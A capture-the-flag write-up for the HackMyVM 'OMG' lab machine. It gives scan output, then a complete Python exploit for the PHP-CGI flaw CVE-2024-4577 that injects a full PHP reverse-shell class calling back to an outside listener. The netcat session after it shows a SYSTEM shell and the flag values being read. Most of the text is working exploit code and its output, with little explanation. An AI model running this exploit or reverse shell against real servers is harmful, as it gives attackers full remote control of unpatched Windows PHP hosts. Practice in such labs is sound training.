---
date: 2025-02-25T16:09:47+08:00
title : 'HackMyVM-OMG'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.31.116 -p $ports -o nmapscan/nmap_tcp

PORT      STATE SERVICE       VERSION
80/tcp    open  http          Apache httpd
| http-title: Free Website Templates
|_Requested resource was http://WIN-H3GNRIMJQ65/dashboard/
|_http-server-header: Apache
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
443/tcp   open  ssl/http      Apache httpd
| tls-alpn:
|_  http/1.1
| http-title: Free Website Templates
|_Requested resource was https://WIN-H3GNRIMJQ65/dashboard/
|_http-server-header: Apache
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=localhost
| Not valid before: 2009-11-10T23:48:47
|_Not valid after:  2019-11-08T23:48:47
445/tcp   open  microsoft-ds?
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49675/tcp open  msrpc         Microsoft Windows RPC
MAC Address: 00:0C:29:20:70:C4 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Microsoft Windows 2022
OS CPE: cpe:/o:microsoft:windows_server_2022
OS details: Microsoft Windows Server 2022
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: WIN-H3GNRIMJQ65, NetBIOS user: <unknown>, NetBIOS MAC: 00:0c:29:20:70:c4 (VMware)
|_clock-skew: -1s
| smb2-time:
|   date: 2025-02-25T08:08:48
|_  start_date: N/A

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 61.45 seconds

$ gobuster dir -k -u https://192.168.190.137/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -b 403,404 -x php,bak,txt,html,sql
/index.php            (Status: 302) [Size: 0] [--> https://192.168.190.137/dashboard/]
/img                  (Status: 301) [Size: 302] [--> https://192.168.190.137/img/]
/dashboard            (Status: 301) [Size: 308] [--> https://192.168.190.137/dashboard/]
/examples             (Status: 503) [Size: 365]
/xampp                (Status: 301) [Size: 304] [--> https://192.168.190.137/xampp/]

https://blog.orange.tw/posts/2024-06-cve-2024-4577-yet-another-php-rce/

exp.py:
import re
import requests
def CVE_2024_4577(url):
    global host
    try:
        if not url.endswith('/'):
            url += '/'
        if url.startswith("http://") or url.startswith("https://"):
            match_after_double_slash = re.search(r'//([^:/]+)', url)
            if match_after_double_slash:
                host = match_after_double_slash.group(1)
        else:
            match_before_slash = re.search(r'^(.+?)/', url)
            if match_before_slash:
                host = match_before_slash.group(1)
        headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'Accept-Encoding': 'gzip, deflate',
            'Accept-Language': 'zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6',
            'Cache-Control': 'max-age=0',
            'Upgrade-Insecure-Requests': '1',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0',
            'Host': host
        }
        uri = 'php-cgi/php-cgi.exe?%ADd+cgi.force_redirect%3d0+%ADd+cgi.redirect_status_env+%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input'
        target_url = url + uri
        php_code = '''<?php
echo '<pre>';
$sh = new Shell('192.168.31.187', 1234);
$sh->run();
unset($sh);
echo '</pre>';
class Shell {
    private $addr  = null;
    private $port  = null;
    private $os    = null;
    private $shell = null;
    private $descriptorspec = array(
        0 => array('pipe', 'r'),
        1 => array('pipe', 'w'),
        2 => array('pipe', 'w')
    );
    private $buffer  = 1024;
    private $clen    = 0;
    private $error   = false;
    public function __construct($addr, $port) {
        $this->addr = $addr;
        $this->port = $port;
    }
    private function detect() {
        $detected = true;
        if (stripos(PHP_OS, 'LINUX') !== false) {
            $this->os    = 'LINUX';
            $this->shell = '/bin/bash';
        } elseif (stripos(PHP_OS, 'WIN32') !== false || stripos(PHP_OS, 'WINNT') !== false || stripos(PHP_OS, 'WINDOWS') !== false) {
            $this->os    = 'WINDOWS';
            $this->shell = 'cmd.exe';
        } else {
            $detected = false;
            echo "SYS_ERROR: Underlying operating system is not supported, script will now exit...\n";
        }
        return $detected;
    }
    private function daemonize() {
        $exit = false;
        if (!function_exists('pcntl_fork')) {
            echo "DAEMONIZE: pcntl_fork() does not exists, moving on...\n";
        } elseif (($pid = @pcntl_fork()) < 0) {
            echo "DAEMONIZE: Cannot fork off the parent process, moving on...\n";
        } elseif ($pid > 0) {
            $exit = true;
            echo "DAEMONIZE: Child process forked off successfully, parent process will now exit...\n";
        } elseif (posix_setsid() < 0) {
            echo "DAEMONIZE: Forked off the parent process but cannot set a new SID, moving on as an orphan...\n";
        } else {
            echo "DAEMONIZE: Completed successfully!\n";
        }
        return $exit;
    }
    private function settings() {
        @error_reporting(0);
        @set_time_limit(0);
        @umask(0);
    }
    private function dump($data) {
        $data = str_replace('<', '&lt;', $data);
        $data = str_replace('>', '&gt;', $data);
        echo $data;
    }
    private function read($stream, $name, $buffer) {
        if (($data = @fread($stream, $buffer)) === false) {
            $this->error = true;
            echo "STRM_ERROR: Cannot read from ${name}, script will now exit...\n";
        }
        return $data;
    }
    private function write($stream, $name, $data) {
        if (($bytes = @fwrite($stream, $data)) === false) {
            $this->error = true;
            echo "STRM_ERROR: Cannot write to ${name}, script will now exit...\n";
        }
        return $bytes;
    }
    private function rw($input, $output, $iname, $oname) {
        while (($data = $this->read($input, $iname, $this->buffer)) && $this->write($output, $oname, $data)) {
            if ($this->os === 'WINDOWS' && $oname === 'STDIN') {
                $this->clen += strlen($data);
            }
            $this->dump($data);
        }
    }
    private function brw($input, $output, $iname, $oname) {
        $fstat = fstat($input);
        $size = $fstat['size'];
        if ($this->os === 'WINDOWS' && $iname === 'STDOUT' && $this->clen) {
            while ($this->clen > 0 && ($bytes = $this->clen >= $this->buffer ? $this->buffer : $this->clen) && $this->read($input, $iname, $bytes)) {
                $this->clen -= $bytes;
                $size -= $bytes;
            }
        }
        while ($size > 0 && ($bytes = $size >= $this->buffer ? $this->buffer : $size) && ($data = $this->read($input, $iname, $bytes)) && $this->write($output, $oname, $data)) {
            $size -= $bytes;
            $this->dump($data);
        }
    }
    public function run() {
        if ($this->detect() && !$this->daemonize()) {
            $this->settings();
            $socket = @fsockopen($this->addr, $this->port, $errno, $errstr, 30);
            if (!$socket) {
                echo "SOC_ERROR: {$errno}: {$errstr}\n";
            } else {
                stream_set_blocking($socket, false);
                $process = @proc_open($this->shell, $this->descriptorspec, $pipes, null, null);
                if (!$process) {
                    echo "PROC_ERROR: Cannot start the shell\n";
                } else {
                    foreach ($pipes as $pipe) {
                        stream_set_blocking($pipe, false);
                    }
                    $status = proc_get_status($process);
                    @fwrite($socket, "SOCKET: Shell has connected! PID: " . $status['pid'] . "\n");
                    do {
                        $status = proc_get_status($process);
                        if (feof($socket)) {
                            echo "SOC_ERROR: Shell connection has been terminated\n";
                            break;
                        } elseif (feof($pipes[1]) || !$status['running']) {
                            echo "PROC_ERROR: Shell process has been terminated\n";
                            break;
                        }
                        $streams = array(
                            'read'   => array($socket, $pipes[1], $pipes[2]),
                            'write'  => null,
                            'except' => null
                        );
                        $num_changed_streams = @stream_select($streams['read'], $streams['write'], $streams['except'], 0);
                        if ($num_changed_streams === false) {
                            echo "STRM_ERROR: stream_select() failed\n";
                            break;
                        } elseif ($num_changed_streams > 0) {
                            if ($this->os === 'LINUX') {
                                if (in_array($socket, $streams['read'])) {
                                    $this->rw($socket, $pipes[0], 'SOCKET', 'STDIN');
                                }
                                if (in_array($pipes[2], $streams['read'])) {
                                    $this->rw($pipes[2], $socket, 'STDERR', 'SOCKET');
                                }
                                if (in_array($pipes[1], $streams['read'])) {
                                    $this->rw($pipes[1], $socket, 'STDOUT', 'SOCKET');
                                }
                            } elseif ($this->os === 'WINDOWS') {
                                if (in_array($socket, $streams['read'])) {
                                    $this->rw($socket, $pipes[0], 'SOCKET', 'STDIN');
                                }
                                if (($fstat = fstat($pipes[2])) && $fstat['size']) {
                                    $this->brw($pipes[2], $socket, 'STDERR', 'SOCKET');
                                }
                                if (($fstat = fstat($pipes[1])) && $fstat['size']) {
                                    $this->brw($pipes[1], $socket, 'STDOUT', 'SOCKET');
                                }
                            }
                        }
                    } while (!$this->error);
                    foreach ($pipes as $pipe) {
                        fclose($pipe);
                    }
                    proc_close($process);
                }
                fclose($socket);
            }
        }
    }
}
'''
        response = requests.post(target_url, headers=headers, data=php_code)
        if response.status_code // 100 == 2 or response.status_code // 100 == 3:
            empty_lines = 0
            first_empty_group = False
            second_empty_group = False
            for line in response.text.split('\n'):
                if line.strip() == "":
                    empty_lines += 1
                else:
                    if empty_lines >= 5 and not first_empty_group:
                        first_empty_group = True
                    elif empty_lines >= 5 and first_empty_group:
                        second_empty_group = True
                    if not second_empty_group:
                        print(line)
                    if second_empty_group:
                        break
                    empty_lines = 0
    except Exception as e:
```

print(f"发生异常: {str(e)}")

```text
if __name__ == '__main__':
    CVE_2024_4577("http://192.168.31.116")

$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [192.168.31.187] from (UNKNOWN) [192.168.31.116] 49682
SOCKET: Shell has connected! PID: 3748
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\xampp\php>whoami
nt authority\system

C:\xampp\php>dir
 Volume in drive C has no label.
 Volume Serial Number is DCC1-9F46

 Directory of C:\xampp\php

12/02/2025  07:41    <DIR>          .
12/02/2025  07:41    <DIR>          ..
12/02/2025  07:40    <DIR>          cfg
12/02/2025  07:40    <DIR>          CompatInfo
27/01/2016  03:02            18?869 CompatInfo.php
12/02/2025  07:40    <DIR>          data
24/10/2023  13:56           137?728 deplister.exe
12/02/2025  07:40    <DIR>          dev
12/02/2025  07:40    <DIR>          docs
12/02/2025  07:40    <DIR>          ext
12/02/2025  07:40    <DIR>          extras
24/10/2023  13:56         1?609?728 glib-2.dll
24/10/2023  13:56            18?944 gmodule-2.dll
24/10/2023  13:56        30?422?016 icudt71.dll
24/10/2023  13:56         3?031?552 icuin71.dll
24/10/2023  13:56            60?928 icuio71.dll
24/10/2023  13:56         2?253?312 icuuc71.dll
12/02/2025  07:40    <DIR>          lib
24/10/2023  13:56         5?199?360 libcrypto-3-x64.dll
24/10/2023  13:56            42?496 libenchant2.dll
24/10/2023  13:56           289?792 libpq.dll
24/10/2023  13:56           209?920 libsasl.dll
24/10/2023  13:56           303?616 libsodium.dll
24/10/2023  13:56         1?646?080 libsqlite3.dll
24/10/2023  13:56           380?928 libssh2.dll
24/10/2023  13:56           778?240 libssl-3-x64.dll
24/10/2023  13:56             3?272 license.txt
12/02/2025  07:40    <DIR>          man
24/10/2023  13:56            49?770 news.txt
24/10/2023  13:56           231?424 nghttp2.dll
12/02/2025  07:41               527 pci
12/02/2025  07:41               568 pci.bat
27/01/2016  03:02             1?260 pci.css
12/02/2025  07:41            17?506 pciconf
12/02/2025  07:41               561 pciconf.bat
12/02/2025  07:41    <DIR>          pear
12/02/2025  07:41             4?359 pear.bat
12/02/2025  07:41             4?725 peardev.bat
12/02/2025  07:41             4?655 pecl.bat
24/10/2023  13:57                43 phar.phar.bat
24/10/2023  13:57            65?969 pharcommand.phar
24/10/2023  13:56            69?120 php-cgi.exe
24/10/2023  13:56            38?400 php-win.exe
24/10/2023  13:56           142?336 php.exe
12/02/2025  08:09            76?829 php.ini
24/10/2023  13:56            75?697 php.ini-development
24/10/2023  13:56            75?845 php.ini-production
24/10/2023  13:56            35?840 php8apache2_4.dll
24/10/2023  13:56           934?126 php8embed.lib
24/10/2023  13:56           277?504 php8phpdbg.dll
24/10/2023  13:56         9?074?176 php8ts.dll
24/10/2023  13:56           279?552 phpdbg.exe
12/02/2025  07:41             2?102 phpunit
12/02/2025  07:41             1?958 phpunit.bat
24/10/2023  13:56            30?888 readme-redist-bins.txt
24/10/2023  13:56             5?215 README.md
12/02/2025  07:40    <DIR>          scripts
24/10/2023  13:56             2?286 snapshot.txt
12/02/2025  07:40    <DIR>          tests
12/02/2025  07:40    <DIR>          tmp
30/03/2013  04:29             1?447 webdriver-test-example.php
12/02/2025  07:40    <DIR>          windowsXamppPhp
12/02/2025  07:40    <DIR>          www
              46 File(s)     57?911?469 bytes
              17 Dir(s)  50?263?547?904 bytes free

C:\Users>cd Administrator
C:\Users\Administrator>cd Desktop

C:\Users\Administrator\Desktop>dir
 Volume in drive C has no label.
 Volume Serial Number is DCC1-9F46

 Directory of C:\Users\Administrator\Desktop

12/02/2025  08:25    <DIR>          .
11/12/2024  08:45    <DIR>          ..
12/02/2025  08:25                33 root.txt
12/02/2025  08:25                33 user.txt
               2 File(s)             66 bytes
               2 Dir(s)  50?263?547?904 bytes free

C:\Users\Administrator\Desktop>type user.txt
4dcd00d9b6c66a0eae4a30aa0c781406

C:\Users\Administrator\Desktop>type root.txt
af70e9322a562983e01a250ca84fe28d
```
